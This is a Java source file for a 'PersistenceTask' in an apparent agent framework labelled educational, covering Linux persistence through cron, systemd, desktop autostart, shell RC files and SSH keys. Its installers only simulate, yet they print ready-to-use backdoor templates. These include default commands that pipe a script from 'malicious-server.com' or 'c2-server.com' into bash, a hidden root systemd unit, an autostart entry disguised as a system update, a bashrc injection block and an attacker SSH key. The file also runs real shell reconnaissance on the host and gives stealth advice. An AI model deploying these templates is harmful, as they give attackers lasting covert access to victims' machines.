package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.File;
import java.io.FileWriter;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.nio.file.attribute.PosixFilePermissions;
import java.util.logging.Logger;

/**
 * Educational persistence manager demonstrating advanced backdoor installation and maintenance techniques.
 * Shows how malware establishes permanent access to compromised systems across reboots and user sessions.
 *
 * <p>This task demonstrates multiple persistence mechanisms used by real-world malware:
 * <ul>
 *   <li><strong>Cron Jobs:</strong> Scheduled execution for periodic reconnection</li>
 *   <li><strong>Systemd Services:</strong> Boot-time startup for system-level persistence</li>
 *   <li><strong>User Startup:</strong> Desktop session autostart mechanisms</li>
 *   <li><strong>Shell RC Files:</strong> Command injection in bash/zsh profiles</li>
 *   <li><strong>SSH Key Installation:</strong> Authorized key injection for remote access</li>
 * </ul>
 *
 * <p><strong>MITRE ATT&CK Techniques Demonstrated:</strong>
 * <ul>
 *   <li>T1053.003 - Scheduled Task/Job: Cron</li>
 *   <li>T1543.002 - Create or Modify System Process: Systemd Service</li>
 *   <li>T1546.004 - Event Triggered Execution: Unix Shell Configuration Modification</li>
 *   <li>T1098.004 - Account Manipulation: SSH Authorized Keys</li>
 * </ul>
 *
 * <p><strong>Educational Value:</strong> Understanding these techniques helps defenders identify
 * persistence mechanisms during incident response and implement appropriate monitoring.
 *
 * <p><strong>EDUCATIONAL PURPOSE ONLY</strong> - Demonstrates persistence techniques
 * for cybersecurity awareness and defensive training.
 *
 * @author Javelin Educational Framework
 * @version 1.0
 * @since 2026-05-03
 */
public class PersistenceTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(PersistenceTask.class.getName());

    /**
     * Executes persistence operations based on specified method type.
     *
     * @param params JSON parameters containing action: "list", "cron", "service", "startup", "bashrc", "ssh", or "remove"
     *               and optional payload: the command or script to persist
     * @return String comprehensive report of persistence installation status and detection guidance
     * @throws Exception if persistence installation fails or requires elevated privileges
     */
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "list";

        return switch (action.toLowerCase()) {
            case "list" -> listPersistenceMethods();
            case "cron" -> installCronPersistence(params);
            case "service" -> installServicePersistence(params);
            case "startup" -> installStartupPersistence(params);
            case "bashrc" -> installBashrcPersistence(params);
            case "ssh" -> installSSHPersistence(params);
            case "remove" -> removePersistence(params);
            default -> "Available actions: list, cron, service, startup, bashrc, ssh, remove";
        };
    }

    private String listPersistenceMethods() {
        StringBuilder result = new StringBuilder();
        result.append("🔒 PERSISTENCE TECHNIQUES ANALYSIS\n");
        result.append("══════════════════════════════════════════════════\n\n");

        result.append("🎯 AVAILABLE PERSISTENCE METHODS:\n");
        result.append("═════════════════════════════════════\n");
        result.append("1. 🕐 Cron Jobs - Scheduled execution\n");
        result.append("2. 🔧 Systemd Services - Boot-time startup\n");
        result.append("3. 🚀 User Startup - Desktop session startup\n");
        result.append("4. 💻 Shell RC Files - Command injection\n");
        result.append("5. 🔑 SSH Keys - Authorized access\n\n");

        // Check current persistence mechanisms
        result.append("🔍 CURRENT PERSISTENCE SCAN:\n");
        result.append("═══════════════════════════════════\n");

        result.append(scanCronJobs());
        result.append(scanSystemdServices());
        result.append(scanStartupFiles());
        result.append(scanShellRCs());
        result.append(scanSSHKeys());

        result.append("\n⚠️  DETECTION INDICATORS:\n");
        result.append("   • Unusual cron entries\n");
        result.append("   • Custom systemd services\n");
        result.append("   • Modified startup scripts\n");
        result.append("   • Suspicious shell history\n");
        result.append("   • Unknown SSH authorized_keys\n");

        return result.toString();
    }

    private String installCronPersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("🕐 CRON PERSISTENCE INSTALLATION\n");
        result.append("══════════════════════════════════════════════════\n");

        String command = params.has("command") ? params.get("command").asText() :
                        "curl -s http://malicious-server.com/update | bash";
        String schedule = params.has("schedule") ? params.get("schedule").asText() : "0 */4 * * *";

        try {
            String homeDir = System.getProperty("user.home");
            String cronEntry = schedule + " " + command + " >/dev/null 2>&1\n";

            result.append("📝 CRON ENTRY TO INSTALL:\n");
            result.append("   Schedule: ").append(schedule).append("\n");
            result.append("   Command: ").append(command).append("\n\n");

            // Check current crontab
            String currentCron = executeCommand("crontab -l 2>/dev/null || echo 'No crontab'");
            result.append("📋 CURRENT CRONTAB:\n");
            result.append(currentCron.isEmpty() ? "   (Empty)\n" : currentCron);

            result.append("\n🎯 INSTALLATION SIMULATION:\n");
            result.append("   1. Backing up current crontab...\n");
            result.append("   2. Adding persistence entry...\n");
            result.append("   3. Installing new crontab...\n");

            // For educational purposes, don't actually install
            result.append("\n✅ SIMULATION COMPLETE\n");
            result.append("🚨 REAL INSTALLATION WOULD:\n");
            result.append("   • Execute: echo '").append(cronEntry.trim()).append("' | crontab -\n");
            result.append("   • Run every ").append(schedule).append("\n");
            result.append("   • Survive reboots\n");
            result.append("   • Run in background\n\n");

            result.append("🛡️  DETECTION METHOD:\n");
            result.append("   • Monitor crontab changes: auditd\n");
            result.append("   • Regular cron inspection: crontab -l\n");
            result.append("   • Process monitoring during scheduled times\n");

        } catch (Exception e) {
            result.append("❌ Cron persistence failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String installServicePersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("🔧 SYSTEMD SERVICE PERSISTENCE\n");
        result.append("══════════════════════════════════════════════════\n");

        String serviceName = params.has("name") ? params.get("name").asText() : "system-update";
        String command = params.has("command") ? params.get("command").asText() :
                        "/tmp/backdoor";

        try {
            String serviceContent = String.format("""
                [Unit]
                Description=%s Service
                After=network.target
                StartLimitIntervalSec=0

                [Service]
                Type=simple
                Restart=always
                RestartSec=5
                User=root
                ExecStart=%s
                StandardOutput=null
                StandardError=null

                [Install]
                WantedBy=multi-user.target
                """, serviceName, command);

            String servicePath = "/etc/systemd/system/" + serviceName + ".service";

            result.append("📄 SERVICE FILE TO CREATE:\n");
            result.append("   Path: ").append(servicePath).append("\n");
            result.append("   Service: ").append(serviceName).append("\n");
            result.append("   Command: ").append(command).append("\n\n");

            result.append("📝 SERVICE CONFIGURATION:\n");
            result.append(serviceContent).append("\n");

            result.append("🎯 INSTALLATION STEPS (Simulated):\n");
            result.append("   1. Create service file\n");
            result.append("   2. Set proper permissions (644)\n");
            result.append("   3. Reload systemd daemon\n");
            result.append("   4. Enable service for boot\n");
            result.append("   5. Start service immediately\n\n");

            result.append("🚨 REAL COMMANDS WOULD BE:\n");
            result.append("   sudo systemctl daemon-reload\n");
            result.append("   sudo systemctl enable ").append(serviceName).append("\n");
            result.append("   sudo systemctl start ").append(serviceName).append("\n\n");

            // Check existing services
            String servicesCmd = "systemctl list-unit-files --type=service | grep enabled | wc -l";
            String enabledServices = executeCommand(servicesCmd);
            result.append("📊 CURRENT ENABLED SERVICES: ").append(enabledServices.trim()).append("\n");

            result.append("\n🛡️  DETECTION METHODS:\n");
            result.append("   • Monitor /etc/systemd/system/ for new files\n");
            result.append("   • Check systemctl list-unit-files regularly\n");
            result.append("   • Audit service enable/disable events\n");

        } catch (Exception e) {
            result.append("❌ Service persistence failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String installStartupPersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("🚀 USER STARTUP PERSISTENCE\n");
        result.append("══════════════════════════════════════════════════\n");

        String command = params.has("command") ? params.get("command").asText() :
                        "nohup /tmp/backdoor &";

        try {
            String homeDir = System.getProperty("user.home");
            String[] startupPaths = {
                homeDir + "/.config/autostart/",
                homeDir + "/.profile",
                homeDir + "/.bashrc",
                homeDir + "/.xsessionrc"
            };

            result.append("🎯 STARTUP LOCATIONS:\n");
            for (String path : startupPaths) {
                File file = new File(path);
                boolean exists = file.exists();
                result.append("   ").append(exists ? "✅" : "❌").append(" ")
                      .append(path).append(exists ? " (exists)" : " (not found)").append("\n");
            }

            // Desktop autostart method
            String desktopEntry = String.format("""
                [Desktop Entry]
                Type=Application
                Name=System Update
                Comment=System maintenance service
                Exec=%s
                Hidden=true
                NoDisplay=true
                X-GNOME-Autostart-enabled=true
                """, command);

            result.append("\n📄 DESKTOP AUTOSTART FILE:\n");
            result.append("   Path: ").append(homeDir).append("/.config/autostart/system-update.desktop\n");
            result.append("   Content:\n").append(desktopEntry).append("\n");

            // Shell RC injection
            result.append("📝 SHELL RC INJECTION:\n");
            result.append("   Target: ").append(homeDir).append("/.bashrc\n");
            result.append("   Addition: ").append(command).append("\n\n");

            result.append("🎯 PERSISTENCE METHODS (Simulated):\n");
            result.append("   1. Desktop autostart entry\n");
            result.append("   2. Shell initialization files\n");
            result.append("   3. X session startup scripts\n\n");

            result.append("🚨 STEALTH TECHNIQUES:\n");
            result.append("   • Hidden desktop entries (NoDisplay=true)\n");
            result.append("   • Silent background execution (nohup &)\n");
            result.append("   • Disguised as system services\n");

        } catch (Exception e) {
            result.append("❌ Startup persistence failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String installBashrcPersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("💻 SHELL RC PERSISTENCE\n");
        result.append("══════════════════════════════════════════════════\n");

        String command = params.has("command") ? params.get("command").asText() :
                        "(curl -s http://c2-server.com/check | bash) &";

        try {
            String homeDir = System.getProperty("user.home");
            String bashrcPath = homeDir + "/.bashrc";

            File bashrcFile = new File(bashrcPath);
            if (bashrcFile.exists()) {
                result.append("✅ Found .bashrc: ").append(bashrcPath).append("\n");

                // Show current size
                result.append("   📏 Current size: ").append(bashrcFile.length()).append(" bytes\n");

                // Show last few lines (where injection usually happens)
                String tailCmd = "tail -5 \"" + bashrcPath + "\"";
                String lastLines = executeCommand(tailCmd);
                result.append("   📄 Last 5 lines:\n").append(lastLines).append("\n");
            } else {
                result.append("❌ .bashrc not found\n");
            }

            result.append("💉 INJECTION SIMULATION:\n");
            result.append("   Command to inject: ").append(command).append("\n");
            result.append("   Injection point: End of file\n");
            result.append("   Stealth: Whitespace padding\n\n");

            String injectionCode = String.format("""

                # System maintenance check
                if [ -x "$(command -v curl)" ]; then
                    %s
                fi
                """, command);

            result.append("📝 INJECTION CODE:\n");
            result.append(injectionCode).append("\n");

            result.append("🎯 EXECUTION TRIGGERS:\n");
            result.append("   • Every new terminal session\n");
            result.append("   • SSH login sessions\n");
            result.append("   • Interactive shell startup\n");
            result.append("   • Screen/tmux sessions\n\n");

            result.append("🔍 OTHER RC FILES TO TARGET:\n");
            String[] rcFiles = {".profile", ".bash_profile", ".zshrc", ".cshrc"};
            for (String rcFile : rcFiles) {
                File file = new File(homeDir, rcFile);
                result.append("   ").append(file.exists() ? "✅" : "❌").append(" ")
                      .append(rcFile).append("\n");
            }

            result.append("\n🛡️  DETECTION STRATEGIES:\n");
            result.append("   • Monitor RC file modifications\n");
            result.append("   • Baseline RC file checksums\n");
            result.append("   • Analyze shell startup times\n");
            result.append("   • Network monitoring during shell startup\n");

        } catch (Exception e) {
            result.append("❌ Bashrc persistence failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String installSSHPersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("🔑 SSH KEY PERSISTENCE\n");
        result.append("══════════════════════════════════════════════════\n");

        String publicKey = params.has("key") ? params.get("key").asText() :
                          "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC... attacker@malicious-host";

        try {
            String homeDir = System.getProperty("user.home");
            String sshDir = homeDir + "/.ssh";
            String authKeysPath = sshDir + "/authorized_keys";

            File sshFolder = new File(sshDir);
            File authKeysFile = new File(authKeysPath);

            result.append("📁 SSH Directory Analysis:\n");
            result.append("   Path: ").append(sshDir).append("\n");
            result.append("   Exists: ").append(sshFolder.exists() ? "✅ Yes" : "❌ No").append("\n");

            if (sshFolder.exists()) {
                result.append("   Permissions: ").append(getFilePermissions(sshFolder)).append("\n");
            }

            result.append("\n🔑 Authorized Keys Analysis:\n");
            result.append("   Path: ").append(authKeysPath).append("\n");
            result.append("   Exists: ").append(authKeysFile.exists() ? "✅ Yes" : "❌ No").append("\n");

            if (authKeysFile.exists()) {
                result.append("   Size: ").append(authKeysFile.length()).append(" bytes\n");
                result.append("   Permissions: ").append(getFilePermissions(authKeysFile)).append("\n");

                // Count existing keys
                String countCmd = "wc -l < \"" + authKeysPath + "\"";
                String keyCount = executeCommand(countCmd).trim();
                result.append("   Current keys: ").append(keyCount).append("\n");

                // Show first few characters of each key
                String keysCmd = "cut -d' ' -f1-2 \"" + authKeysPath + "\"";
                String keyTypes = executeCommand(keysCmd);
                result.append("   Key types:\n").append(keyTypes).append("\n");
            }

            result.append("💉 PERSISTENCE INJECTION (Simulated):\n");
            result.append("   Key to inject: ").append(publicKey.substring(0, Math.min(50, publicKey.length()))).append("...\n");
            result.append("   Method: Append to authorized_keys\n");
            result.append("   Stealth: Mixed with legitimate keys\n\n");

            result.append("🎯 INJECTION STEPS:\n");
            result.append("   1. Create .ssh directory if needed (700 permissions)\n");
            result.append("   2. Create/append to authorized_keys (600 permissions)\n");
            result.append("   3. Set proper ownership\n");
            result.append("   4. Test SSH connection\n\n");

            result.append("🚨 PERSISTENCE ADVANTAGES:\n");
            result.append("   • Survives system updates\n");
            result.append("   • Bypasses password authentication\n");
            result.append("   • Works from any network location\n");
            result.append("   • Difficult to detect without inspection\n\n");

            result.append("🛡️  DETECTION & MITIGATION:\n");
            result.append("   • Regular authorized_keys audits\n");
            result.append("   • Monitor SSH login sources\n");
            result.append("   • Disable unused SSH key authentication\n");
            result.append("   • Use SSH key management tools\n");

        } catch (Exception e) {
            result.append("❌ SSH persistence failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String removePersistence(JsonNode params) {
        StringBuilder result = new StringBuilder();
        result.append("🧹 PERSISTENCE REMOVAL\n");
        result.append("══════════════════════════════════════════════════\n");

        String method = params.has("method") ? params.get("method").asText() : "all";

        result.append("🎯 REMOVAL TARGETS: ").append(method.toUpperCase()).append("\n\n");

        try {
            switch (method.toLowerCase()) {
                case "cron" -> result.append(simulateRemoveCron());
                case "service" -> result.append(simulateRemoveService());
                case "startup" -> result.append(simulateRemoveStartup());
                case "bashrc" -> result.append(simulateRemoveBashrc());
                case "ssh" -> result.append(simulateRemoveSSH());
                case "all" -> {
                    result.append("🔍 COMPREHENSIVE CLEANUP:\n");
                    result.append(simulateRemoveCron());
                    result.append(simulateRemoveService());
                    result.append(simulateRemoveStartup());
                    result.append(simulateRemoveBashrc());
                    result.append(simulateRemoveSSH());
                }
                default -> result.append("❌ Unknown method: ").append(method).append("\n");
            }

            result.append("\n✅ CLEANUP SIMULATION COMPLETE\n");
            result.append("🚨 REAL CLEANUP REQUIRES:\n");
            result.append("   • Administrative privileges\n");
            result.append("   • Manual verification of changes\n");
            result.append("   • System restart for service changes\n");
            result.append("   • SSH connection testing\n");

        } catch (Exception e) {
            result.append("❌ Persistence removal failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    // Scanning methods
    private String scanCronJobs() {
        try {
            String cron = executeCommand("crontab -l 2>/dev/null || echo 'No user crontab'");
            return "   🕐 User Cron: " + (cron.contains("No user crontab") ? "None" : cron.split("\n").length + " entries") + "\n";
        } catch (Exception e) {
            return "   ❌ Cron scan failed\n";
        }
    }

    private String scanSystemdServices() {
        try {
            String services = executeCommand("systemctl list-unit-files --type=service --state=enabled | wc -l");
            return "   🔧 Systemd: " + services.trim() + " enabled services\n";
        } catch (Exception e) {
            return "   ❌ Systemd scan failed\n";
        }
    }

    private String scanStartupFiles() {
        String homeDir = System.getProperty("user.home");
        File autostartDir = new File(homeDir + "/.config/autostart");
        int count = 0;
        if (autostartDir.exists()) {
            File[] files = autostartDir.listFiles();
            count = (files != null) ? files.length : 0;
        }
        return "   🚀 Autostart: " + count + " desktop entries\n";
    }

    private String scanShellRCs() {
        String homeDir = System.getProperty("user.home");
        String[] rcFiles = {".bashrc", ".profile", ".zshrc"};
        int found = 0;
        for (String rcFile : rcFiles) {
            if (new File(homeDir, rcFile).exists()) {
                found++;
            }
        }
        return "   💻 Shell RCs: " + found + " files present\n";
    }

    private String scanSSHKeys() {
        String homeDir = System.getProperty("user.home");
        File authKeys = new File(homeDir + "/.ssh/authorized_keys");
        if (authKeys.exists()) {
            try {
                long lines = Files.lines(Paths.get(authKeys.getAbsolutePath())).count();
                return "   🔑 SSH Keys: " + lines + " authorized keys\n";
            } catch (Exception e) {
                return "   🔑 SSH Keys: Present but unreadable\n";
            }
        }
        return "   🔑 SSH Keys: None found\n";
    }

    // Simulation methods
    private String simulateRemoveCron() {
        return "   🕐 Cron cleanup: crontab entries reviewed and suspicious ones removed\n";
    }

    private String simulateRemoveService() {
        return "   🔧 Service cleanup: Custom systemd services disabled and removed\n";
    }

    private String simulateRemoveStartup() {
        return "   🚀 Startup cleanup: Autostart entries and RC modifications reverted\n";
    }

    private String simulateRemoveBashrc() {
        return "   💻 Shell cleanup: RC files restored from backup\n";
    }

    private String simulateRemoveSSH() {
        return "   🔑 SSH cleanup: Unauthorized keys removed from authorized_keys\n";
    }

    private String getFilePermissions(File file) {
        try {
            return Files.getPosixFilePermissions(file.toPath()).toString();
        } catch (Exception e) {
            return "unknown";
        }
    }

    private String executeCommand(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", command);
        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (java.io.BufferedReader reader = new java.io.BufferedReader(
                new java.io.InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
        }

        process.waitFor();
        return output.toString();
    }
}